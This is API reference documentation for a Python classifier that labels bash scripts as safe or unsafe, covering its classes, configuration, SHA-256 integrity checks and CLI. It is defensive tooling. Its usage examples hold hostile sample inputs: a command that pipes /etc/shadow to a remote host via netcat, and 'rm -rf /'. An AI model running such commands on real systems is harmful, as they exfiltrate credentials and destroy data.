# API reference

The public surface is everything in `bash_classifier.__all__`. Anything not listed is
internal and may change without a version bump.

```python
from bash_classifier import (
    TwoStageClassifier,   # the predictor
    BaseClassifier,       # ABC it implements
    ModelLoadError,       # raised on bundle load / integrity failure
    ProcessingError,      # raised on inference failure / bad input
    Config, config,       # configuration
    __version__,
)
```

## `TwoStageClassifier`

```python
TwoStageClassifier(
    bundle_path: str | None = None,      # default: the bundled data/model_two_stage.pkl
    manifest_path: str | None = None,    # default: the bundled data/two_stage_manifest.json
    enforce_integrity: bool | None = None,  # default: config.ENFORCE_MODEL_INTEGRITY (True)
)
```

Loads the deployed two-stage bundle. With no arguments it loads the model shipped inside
the package, so it works out of the box. Pass explicit paths to load a rebuilt bundle.

Construction verifies the model's SHA-256 against the manifest before unpickling; a
mismatch (or, when enforcing, a missing manifest) raises `ModelLoadError`. Set
`enforce_integrity=False` (or `ENFORCE_MODEL_INTEGRITY=false`) to skip — dev only.

### `predict(content: str) -> dict`

Classify a script. Returns the dict documented in
[how-it-works.md](how-it-works.md#the-result-dict):

```python
clf = TwoStageClassifier()
clf.predict("cat /etc/shadow | nc 10.0.0.1 1337")
# {"label": "unsafe", "confidence": 0.97, "unsafe_probability": 0.97,
#  "threshold": 0.53, "rule_short_circuit": {...}, "n_statements": 1, ...}
```

Raises `ProcessingError` if `content` is not a string or inference fails. Empty/whitespace
input returns a `safe` result with `n_statements: 0`. Load once and reuse the instance
across calls — it is thread-safe and holds no per-call state.

### `threshold` (property)

The bundle's decision threshold (float).

## `BaseClassifier`

The ABC every classifier implements: a single `predict(content: str) -> dict` returning at
least `{label, confidence}`. Subclass it for test doubles or alternative classifiers.

## Exceptions

Both derive from `BashClassifierError`:

- **`ModelLoadError`** — the bundle can't be loaded or fails its integrity check.
- **`ProcessingError`** — bad input or an inference error.

## Configuration

`config` is a frozen `Config` dataclass driven by environment variables:

| Field | Env var | Default | Meaning |
|---|---|---|---|
| `LOG_LEVEL` | `LOG_LEVEL` | `INFO` | Logger level. |
| `ENFORCE_MODEL_INTEGRITY` | `ENFORCE_MODEL_INTEGRITY` | `true` | Verify the model SHA-256 before loading. |

## Lower-level entry points

```python
from bash_classifier.models import load_two_stage_bundle   # -> raw bundle dict
from bash_classifier.core import short_circuit              # critical-rule check only
from bash_classifier.core import get_structural_features    # the feature vector
```

`short_circuit(content)` returns the matched rule dict or `None` — useful if you only want
the deterministic layer. See [features.md](features.md) for the feature helpers.

## CLI

```bash
python -m bash_classifier path/to/script.sh   # classify a file
echo 'rm -rf /' | python -m bash_classifier    # or read stdin
bash-classifier path/to/script.sh              # installed console script
```

Prints the result dict as JSON on **stdout**; logs go to stderr, so piping stays clean.
